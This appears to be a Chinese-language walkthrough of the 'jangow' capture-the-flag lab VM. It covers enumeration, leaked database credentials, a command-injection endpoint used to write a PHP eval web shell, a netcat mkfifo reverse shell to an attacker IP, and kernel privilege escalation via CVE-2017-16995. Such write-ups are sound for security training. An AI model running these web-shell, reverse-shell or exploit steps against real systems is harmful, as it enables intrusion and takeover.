# jangow靶场

ip`192.168.164.164`

sites目录下一个网站

使用Bootstrap框架

扫出21和80端口

dirb扫目录太少，使用dirsearch扫出更多目录

其中的`[http://192.168.164.164/.backup](http://192.168.164.164/.backup)`下有一些数据库信息

```
$servername = "localhost";
$database = "jangow01";
$username = "jangow01";
$password = "abygurl69";
// Create connection
$conn = mysqli_connect($servername, $username, $password, $database);
// Check connection
if (!$conn) {
    die("Connection failed: " . mysqli_connect_error());
}
echo "Connected successfully";
mysqli_close($conn);
```

**这是ftp登录账户密码**

`[http://192.168.164.164/site/busque.php?buscar](http://192.168.164.164/site/busque.php?buscar)`是命令执行

`echo '<?php @eval($_POST[123]);?>' > shell.php`

这里123不能用引号

写入成功antsword连

  

`jangow01`看passwd发现用户名

进这个用户目录下看

![](../../assets/1784720816759-080afa86-6816-4b91-8b5-43ffdc57.png)

user.txt`d41d8cd98f00b204e9800998ecf8427e`这是空字符串的md5值

`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.164.151 443 >/tmp/f`反弹成功，这个靶场很多端口都不能反弹，要逐个试试

wordpress下有账户密码

使用45010.c

`gcc cve-2017-16995.c -o cve-2017-16995`

这里靶机不能用wget接受文件，使用antsword上传

![](../../assets/1784772188255-de694533-0eec-4fb3-8ed-157258ab.png)
